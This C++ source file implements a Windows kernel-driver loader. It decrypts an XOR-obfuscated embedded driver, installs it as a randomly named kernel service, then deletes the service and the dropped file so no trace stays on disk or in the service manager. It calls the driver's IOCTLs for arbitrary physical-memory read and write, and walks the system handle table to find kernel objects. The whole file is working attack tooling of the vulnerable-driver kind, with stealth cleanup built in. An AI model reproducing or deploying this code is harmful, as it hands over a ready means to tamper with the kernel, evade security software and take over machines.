#include "tb/driver.h"

#include <windows.h>
#include <winternl.h>
#include <winsvc.h>

#include <cstring>
#include <vector>

#include "tb/phys.h"

#pragma comment(lib, "advapi32.lib")

extern "C" BOOLEAN NTAPI SystemFunction036(PVOID buffer, ULONG length);

namespace tb {
namespace {

constexpr wchar_t kDevicePath[] = L"\\\\.\\ALSysIO";

constexpr DWORD kIoctlRead = 0x9C402618;
constexpr DWORD kIoctlWrite = 0x9C40261C;

struct ReadRequest {
    uint64_t pa;
    uint32_t size;
    uint32_t pad;
};

struct WriteRequest {
    uint64_t pa;
    uint32_t size;
    uint8_t data[4];
};

void random_name(wchar_t* out, size_t chars) {
    static const wchar_t alphabet[] = L"abcdefghijklmnopqrstuvwxyz0123456789";
    uint8_t raw[64] = {};
    if (!SystemFunction036(raw, (ULONG)sizeof(raw))) {
        uint64_t fallback = GetTickCount64() ^ (uint64_t)GetCurrentThreadId() << 32;
        std::memcpy(raw, &fallback, sizeof(fallback));
    }
    for (size_t i = 0; i < chars; ++i)
        out[i] = alphabet[raw[i] % (sizeof(alphabet) / sizeof(alphabet[0]) - 1)];
    out[chars] = 0;
}

bool enable_privilege(const wchar_t* name) {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token))
        return false;
    LUID luid = {};
    bool ok = false;
    if (LookupPrivilegeValueW(nullptr, name, &luid)) {
        TOKEN_PRIVILEGES tp = {};
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ok = AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), nullptr, nullptr) != FALSE &&
             GetLastError() == ERROR_SUCCESS;
    }
    CloseHandle(token);
    return ok;
}

extern "C" NTSTATUS NTAPI NtQuerySystemInformation(SYSTEM_INFORMATION_CLASS, PVOID, ULONG, PULONG);

struct HandleEntry {
    void* object;
    ULONG_PTR pid;
    ULONG_PTR handle;
    ULONG access;
    USHORT creator;
    USHORT type;
    ULONG attributes;
    ULONG reserved;
};

struct HandleSnapshot {
    ULONG_PTR count;
    ULONG_PTR reserved;
    HandleEntry entries[1];
};

} // namespace

bool EmbeddedImage(std::vector<uint8_t>& out) {
    extern const unsigned long long g_image_seed;
    extern const unsigned long long g_image_size;
    extern const unsigned char g_image_data[];

    if (!g_image_size) return false;
    out.resize((size_t)g_image_size);

    uint64_t state = g_image_seed;
    size_t i = 0;
    while (i < out.size()) {
        state += 0x9E3779B97F4A7C15ull;
        uint64_t z = state;
        z = (z ^ (z >> 30)) * 0xBF58476D1CE4E5B9ull;
        z = (z ^ (z >> 27)) * 0x94D049BB133111EBull;
        z ^= z >> 31;
        for (int b = 0; b < 8 && i < out.size(); ++b, ++i)
            out[i] = (uint8_t)(g_image_data[i] ^ (z >> (b * 8)));
    }
    return true;
}

Driver::~Driver() {
    if (device_ != INVALID_HANDLE_VALUE) CloseHandle(device_);
}

bool Driver::OpenDevice() {
    device_ = CreateFileW(kDevicePath, GENERIC_READ | GENERIC_WRITE,
                          FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
    return device_ != INVALID_HANDLE_VALUE;
}

std::wstring RandomStem(size_t chars) {
    wchar_t buffer[32] = {};
    const size_t capacity = sizeof(buffer) / sizeof(buffer[0]) - 1;
    if (chars > capacity) chars = capacity;
    random_name(buffer, chars);
    return std::wstring(buffer);
}

Driver::Status Driver::Load(bool keep_service) {
    enable_privilege(L"SeLoadDriverPrivilege");
    enable_privilege(L"SeDebugPrivilege");
    enable_privilege(L"SeProfileSingleProcessPrivilege");

    if (OpenDevice()) return Status::Ok; // already loaded, common after a restart of the loader

    std::vector<uint8_t> image;
    if (!EmbeddedImage(image)) return Status::ImageMissing;

    wchar_t temp[MAX_PATH] = {};
    if (!GetTempPathW(MAX_PATH, temp)) return Status::FileWrite;

    wchar_t stem[9] = {};
    random_name(stem, 8);
    image_path_ = std::wstring(temp) + stem + L".sys";

    HANDLE file = CreateFileW(image_path_.c_str(), GENERIC_WRITE, 0, nullptr,
                              CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return Status::FileWrite;
    DWORD written = 0;
    BOOL ok = WriteFile(file, image.data(), (DWORD)image.size(), &written, nullptr);
    CloseHandle(file);
    std::memset(image.data(), 0, image.size());
    if (!ok || written != image.size()) {
        DeleteFileW(image_path_.c_str());
        return Status::FileWrite;
    }

    random_name(stem, 8);
    service_ = stem;

    SC_HANDLE manager = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CREATE_SERVICE);
    if (!manager) {
        DeleteFileW(image_path_.c_str());
        return Status::ServiceCreate;
    }

    std::wstring nt_path = L"\\??\\" + image_path_;
    SC_HANDLE service = CreateServiceW(
        manager, service_.c_str(), service_.c_str(), SERVICE_START,
        SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE,
        nt_path.c_str(), nullptr, nullptr, nullptr, nullptr, nullptr);
    if (!service) {
        CloseServiceHandle(manager);
        DeleteFileW(image_path_.c_str());
        return Status::ServiceCreate;
    }

    BOOL started = StartServiceW(service, 0, nullptr);
    DWORD start_error = GetLastError();
    if (!started && start_error != ERROR_SERVICE_ALREADY_RUNNING) {
        DeleteService(service);
        CloseServiceHandle(service);
        CloseServiceHandle(manager);
        DeleteFileW(image_path_.c_str());
        return Status::ServiceStart;
    }

    // Image is live. Nothing about this load should survive on disk or in SCM
    // once keep_service is off, which is the only mode the product uses.
    if (!keep_service) DeleteService(service);
    fresh_ = true;
    CloseServiceHandle(service);
    CloseServiceHandle(manager);
    DeleteFileW(image_path_.c_str());
    image_path_.clear();

    if (!OpenDevice()) return Status::DeviceOpen;
    return Status::Ok;
}

bool Driver::ReadPhys(uint64_t pa, void* dst, size_t len) const {
    if (device_ == INVALID_HANDLE_VALUE) return false;
    auto* out = static_cast<uint8_t*>(dst);
    while (len) {
        // One page per call: the driver maps the range itself and chokes on
        // crossings.
        uint32_t offset = (uint32_t)(pa & 0xFFF);
        uint32_t chunk = (uint32_t)(len > 0x1000 - offset ? 0x1000 - offset : len);
        ReadRequest request = {pa, chunk, 0};
        DWORD returned = 0;
        if (!DeviceIoControl(device_, kIoctlRead, &request, sizeof(request), out, chunk,
                             &returned, nullptr) ||
            returned != chunk) {
            return false;
        }
        pa += chunk;
        out += chunk;
        len -= chunk;
    }
    return true;
}

bool Driver::WriteDword(uint64_t pa, uint32_t value) const {
    if (device_ == INVALID_HANDLE_VALUE) return false;
    WriteRequest request = {};
    request.pa = pa;
    request.size = 4;
    std::memcpy(request.data, &value, 4);
    DWORD returned = 0;
    return DeviceIoControl(device_, kIoctlWrite, &request, sizeof(request), nullptr, 0,
                           &returned, nullptr) != FALSE;
}

bool Driver::WritePhys(uint64_t pa, const void* src, size_t len) const {
    auto* in = static_cast<const uint8_t*>(src);
    while (len) {
        uint32_t value = 0;
        size_t take = len < 4 ? len : 4;
        std::memcpy(&value, in, take);
        if (!WriteDword(pa, value)) return false;
        pa += take;
        in += take;
        len -= take;
    }
    return true;
}

bool Driver::Stop() {
    if (device_ != INVALID_HANDLE_VALUE) {
        CloseHandle(device_);
        device_ = INVALID_HANDLE_VALUE;
    }
    if (service_.empty()) return true;

    SC_HANDLE manager = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!manager) return false;
    SC_HANDLE service = OpenServiceW(manager, service_.c_str(), SERVICE_STOP | DELETE);
    bool ok = true;
    if (service) {
        SERVICE_STATUS status = {};
        ControlService(service, SERVICE_CONTROL_STOP, &status);
        ok = DeleteService(service) != FALSE;
        CloseServiceHandle(service);
    }
    CloseServiceHandle(manager);
    return ok;
}

bool Driver::ResolveObjects(const Phys& phys) {
    ULONG size = 0x10000;
    std::vector<uint8_t> buffer;
    NTSTATUS status = (NTSTATUS)0xC0000004;
    for (int attempt = 0; attempt < 8; ++attempt) {
        buffer.resize(size);
        status = NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS)64, buffer.data(),
                                          (ULONG)buffer.size(), &size);
        if (status != (NTSTATUS)0xC0000004 && status != (NTSTATUS)0xC0000023) break;
        size += 0x10000;
    }
    if (status < 0) return false;

    auto* snapshot = reinterpret_cast<HandleSnapshot*>(buffer.data());
    uint64_t object = 0;
    for (ULONG_PTR i = 0; i < snapshot->count; ++i) {
        const auto& entry = snapshot->entries[i];
        if (entry.pid == (ULONG_PTR)GetCurrentProcessId() &&
            entry.handle == (ULONG_PTR)device_) {
            object = (uint64_t)entry.object;
            break;
        }
    }
    if (!object) return false;
    file_object_ = (void*)object;

    uint64_t device_object = 0;
    if (!phys.Read(object + 0x08, device_object) || !device_object) return false;
    device_object_ = (void*)device_object;

    uint64_t driver_object = 0;
    if (!phys.Read(device_object + 0x08, driver_object) || !driver_object) return false;
    driver_object_ = (void*)driver_object;
    return true;
}

} // namespace tb


